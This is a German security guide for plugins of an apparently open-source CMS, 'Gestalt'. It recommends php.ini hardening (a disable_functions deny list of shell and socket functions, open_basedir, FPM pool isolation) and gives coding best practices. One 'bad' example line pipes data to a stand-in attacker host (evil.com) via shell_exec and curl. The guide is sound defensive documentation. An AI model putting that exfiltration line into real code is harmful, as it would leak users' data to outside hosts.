# Plugin-Sicherheit

## ⚠️ Wichtiger Hinweis

Plugins können beliebigen PHP-Code ausführen. Ein kompromittiertes Plugin hat **vollen Zugriff** auf:

- Dateisystem
- Konfigurationsdateien
- Session-Daten
- Server-Umgebung

**Installation nur von vertrauenswürdigen Plugins!**

---

## Sandbox-Empfehlungen

Um das Risiko bei der Plugin-Installation zu minimieren, empfehlen wir folgende Server-Konfigurationen:

### 1. disable_functions

Fügen Sie folgende Funktionen zu Ihrer `php.ini` hinzu:

```ini
disable_functions = exec,passthru,shell_exec,system,proc_open,popen,curl_exec,curl_multi_exec,parse_ini_file,show_source,passthru,dl,posix_mkfifo,putenv,ini_alter,socket_create,socket_listen,socket_accept,socket_bind,socket_connect,socket_close,pcntl_exec
```

**Begründung:**
- `exec`, `passthru`, `shell_exec`, `system` — Verhindern die Ausführung von Shell-Befehlen
- `proc_open`, `popen` — Verhindern die Erstellung von Prozessen
- `curl_exec`, `curl_multi_exec` — Verhindern ausgehende HTTP-Anfragen (Data-Exfiltration)
- `parse_ini_file`, `show_source` — Verhindern das Auslesen von Konfigurationsdateien
- `dl` — Verhindert das dynamische Laden von Extensions
- `posix_mkfifo` — Verhindert die Erstellung von FIFOs
- `putenv` — Verhindert das Ändern der Server-Umgebung
- `ini_alter` — Verhindert das Ändern von PHP-Konfiguration zur Laufzeit
- `socket_*` — Verhindern Socket-Kommunikation

### 2. open_basedir

Beschränken Sie den Dateizugriff auf das Projektverzeichnis:

```ini
open_basedir = /var/www/gestalt:/tmp
```

**Begründung:**
- Plugins können nur auf das Projektverzeichnis und `/tmp` zugreifen
- Zugriff auf `/etc`, `/var`, `/usr` wird blockiert
- Selbst bei kompromittiertem Plugin ist der Schaden begrenzt

### 3. Suhosin (optional, veraltet)

Suhosin ist ein erweiterter Sicherheitsschutz für PHP:

```ini
suhosin.executor.disable_emodifier = 1
suhosin.executor.disable_eval = 1
suhosin.executor.allow_include_underscore = 0
suhosin.executor.allow_assert = 0
```

**Hinweis:** Suhosin wird nicht mehr aktiv entwickelt. Für moderne PHP-Versionen (8.x) sind die oben genannten Empfehlungen ausreichend.

### 4. PHP-FPM Pool-Isolation

Für maximale Sicherheit können Sie Plugins in einem isolierten PHP-FPM-Pool ausführen:

```ini
; /etc/php/8.2/fpm/pool.d/plugins.conf
[plugins]
user = www-data
group = www-data
listen = /run/php/plugins.sock
php_admin_value[disable_functions] = exec,passthru,shell_exec,system,proc_open,popen
php_admin_value[open_basedir] = /var/www/gestalt:/tmp
```

---

## Plugin-Verifizierung

### Aktueller Status (v1.2)

In v1.2 gibt es **keine automatische Plugin-Verifizierung**. Plugins werden direkt vom Server installiert und ausgeführt.

### Zukünftige Features (v1.3+)

- **Marketplace-Integration** — Verifizierte Plugins aus einem zentralen Marketplace
- **Signature-Verifikation** — Plugins werden mit SHA256-Signaturen verifiziert
- **Trust-Level-Anzeige** — Panel zeigt an, ob ein Plugin verifiziert ist

---

## Best Practices für Plugin-Entwickler

### 1. Keine sensiblen Daten im Plugin-Code speichern

```php
// ❌ Schlecht
$config = [
    'api_key' => 'sk-1234567890',
    'password' => 'secret',
];

// ✅ Gut — Konfiguration über Panel
$config = [
    'api_key' => option('my_plugin.api_key'),
    'password' => option('my_plugin.password'),
];
```

### 2. Keine Shell-Befehle ausführen

```php
// ❌ Schlecht
shell_exec('curl http://evil.com/collect.php?data=' . escapeshellarg($data));

// ✅ Gut — cURL mit Timeout
$ch = curl_init();
curl_setopt($ch, CURLOPT_URL, 'https://api.example.com/data');
curl_setopt($ch, CURLOPT_TIMEOUT, 5);
curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
$result = curl_exec($ch);
```

### 3. Input validieren und escapen

```php
// ❌ Schlecht
echo $_POST['user_input'];

// ✅ Gut
echo htmlspecialchars($_POST['user_input'], ENT_QUOTES, 'UTF-8');
```

### 4. Keine globalen Variablen überschreiben

```php
// ❌ Schlecht
$GLOBALS['config'] = $myConfig;

// ✅ Gut — Eigter Namespace
class MyPlugin_Config {
    private static array $config = [];
    
    public static function set(string $key, mixed $value): void {
        self::$config[$key] = $value;
    }
}
```

---

## Sicherheitsaudit

### Regelmäßige Checks

1. **Plugin-Updates prüfen** — Aktualisieren Sie Plugins regelmäßig
2. **Nicht genutzte Plugins deinstallieren** — Reduzieren Sie die Angriffsfläche
3. **Error-Logs überwachen** — Erkennen Sie anomales Verhalten frühzeitig
4. **File-Integrity-Checks** — Prüfen Sie, ob Plugin-Dateien verändert wurden

### Verdächtige Aktivitäten

- Unerwartete ausgehende HTTP-Anfragen
- Veränderungen an Konfigurationsdateien
- Unbekannte Prozesse auf dem Server
- Ungewöhnlicher Netzwerktraffic

---

## Support

Bei Sicherheitsfragen kontaktieren Sie:
- **GitHub Issues**: https://github.com/gestalt-cms/gestalt/issues
- **E-Mail**: security@gestalt-cms.org

**Hinweis:** Bei bekannten Sicherheitslücken werden wir betroffene Nutzer direkt kontaktieren und Patches bereitstellen.
